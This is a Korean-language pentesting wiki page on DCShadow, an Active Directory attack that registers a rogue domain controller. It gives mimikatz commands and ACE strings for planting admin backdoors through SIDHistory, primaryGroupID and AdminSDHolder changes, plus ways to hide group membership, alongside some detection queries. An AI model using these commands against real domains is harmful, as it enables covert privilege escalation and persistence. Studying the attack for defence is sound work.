# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

이 방식은 AD에 **새 도메인 컨트롤러**를 등록한 뒤 이를 사용해 지정된 개체의 특성(SIDHistory, SPN 등)을 **푸시**하며, **수정 사항**에 관한 **로그**를 **남기지 않습니다** . **DA** 권한이 있어야 하며 **루트 도메인** 안에 있어야 합니다.\
잘못된 데이터를 사용하면 꽤 보기 흉한 로그가 생성된다는 점에 유의하세요.<sup>[[2]](#references)</sup>

공격을 수행하려면 mimikatz 인스턴스 2개가 필요합니다. 하나는 SYSTEM 권한으로 RPC 서버를 시작하고(여기서 수행할 변경 사항을 지정해야 합니다), 다른 하나는 값을 푸시하는 데 사용됩니다:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

**`elevate::token`** 을 사용해도 `mimikatz1` 세션에서는 작동하지 않습니다. 이 명령은 스레드의 권한을 높이지만, 여기서는 **프로세스의 권한**을 높여야 합니다.\
또한 "LDAP" 개체를 선택할 수도 있습니다: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

DA 계정이나 다음 최소 권한을 가진 사용자로 변경 사항을 푸시할 수 있습니다:

- **도메인 개체**:
  - _DS-Install-Replica_ (도메인에서 복제본 추가/제거)
  - _DS-Replication-Manage-Topology_ (복제 토폴로지 관리)
  - _DS-Replication-Synchronize_ (복제 동기화)
- **Sites 개체** (및 해당 하위 개체), **Configuration 컨테이너** 내:
  - _자식 생성 및 자식 삭제_
- **DC로 등록된 컴퓨터**의 개체:
  - _WriteProperty_ (Write 아님)
- **대상 개체**:
  - _WriteProperty_ (Write 아님)

[**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1)를 사용하면 권한이 없는 사용자에게 이러한 권한을 부여할 수 있습니다(이 경우 로그가 일부 남는다는 점에 유의하세요). DA 권한을 갖는 것보다 훨씬 더 제한적입니다.\
예: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` 사용자 이름 _**student1**_ 로 컴퓨터 _**mcorp-student1**_ 에 로그인하면 개체 _**root1user**_ 에 대한 DCShadow 권한이 있습니다.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>DCShadow를 사용해 백도어 만들기

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>기본 그룹 악용, 열거 누락 및 탐지

- `primaryGroupID`는 그룹 `member` 목록과 별개의 특성입니다. DCShadow/DSInternals는 온박스 LSASS 적용 없이 이 값을 직접 쓸 수 있습니다(예: **Domain Admins**에 대해 `primaryGroupID=512`로 설정). 하지만 AD는 여전히 사용자를 **이동**시킵니다. PGID를 변경하면 이전 주 그룹에서 항상 멤버십이 제거되며(대상 그룹이 무엇이든 동일하게 동작함), 따라서 이전 주 그룹 멤버십을 유지할 수 없습니다.<sup>[[1]](#references)</sup>
- 기본 도구(`ADUC`, `Remove-ADGroupMember`)로는 사용자를 현재 주 그룹에서 제거할 수 없으므로, PGID를 변경하려면 일반적으로 디렉터리에 직접 써야 합니다(DCShadow/`Set-ADDBPrimaryGroup`).
- 멤버십 보고 결과는 일관되지 않습니다:
  - 주 그룹에서 파생된 멤버를 **포함** : `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - 주 그룹에서 파생된 멤버를 **포함하지 않음** : `Get-ADGroup "Domain Admins" -Properties member`, `member` 특성을 확인하는 ADSI Edit, `Get-ADUser <user> -Properties memberOf`.
- 재귀 검사는 **주 그룹 자체가 중첩된 경우** 주 그룹 구성원을 놓칠 수 있습니다(예: 사용자의 PGID가 Domain Admins 내 중첩 그룹을 가리키는 경우). `Get-ADGroupMember -Recursive` 또는 LDAP 재귀 필터는 재귀 과정에서 주 그룹을 명시적으로 확인하지 않는 한 해당 사용자를 반환하지 않습니다.
- DACL 트릭: 공격자는 사용자 객체의 `primaryGroupID`에 대해 **ReadProperty를 거부**하거나(AdminSDHolder로 보호되지 않는 그룹의 경우) 그룹의 `member` 특성에 대해 거부하여 대부분의 PowerShell 쿼리에서 실제 멤버십을 숨길 수 있습니다. `net group`은 여전히 멤버십을 확인합니다. AdminSDHolder로 보호되는 그룹은 이러한 거부 설정을 초기화합니다.

탐지/모니터링 예시:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

권한 있는 그룹을 교차 검증하려면 `Get-ADGroupMember` 출력과 `Get-ADGroup -Properties member` 또는 ADSI Edit을 비교해 `primaryGroupID`나 숨겨진 특성으로 인한 불일치를 찾아냅니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - DCShadow를 사용해 DCShadow 권한 부여(변경된 권한 로그 없음)

사용자 SID를 가진 다음 ACE를 끝에 추가해야 합니다:<sup>[[2]](#references)</sup>

- 도메인 객체:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- 공격자 컴퓨터 객체: `(A;;WP;;;UserSID)`
- 대상 사용자 객체: `(A;;WP;;;UserSID)`
- Configuration 컨테이너의 Sites 객체: `(A;CI;CCDC;;;UserSID)`

객체의 현재 ACE를 가져오려면: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

이 경우에는 한 번만 변경하는 것이 아니라 **여러 번 변경**해야 합니다. **mimikatz1 세션** (RPC 서버)에서 변경할 때마다 **`/stack` 매개변수**를 사용합니다. 그런 다음 악성 서버에 쌓인 모든 변경 사항을 적용하려면 **`/push`** 를 한 번만 실행하면 됩니다.

[**ired.team에서 DCShadow에 관한 자세한 정보를 확인하세요.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [TrustedSec - 기본 그룹 동작, 보고 및 악용에 관한 탐구](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [ired.team의 DCShadow 설명](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
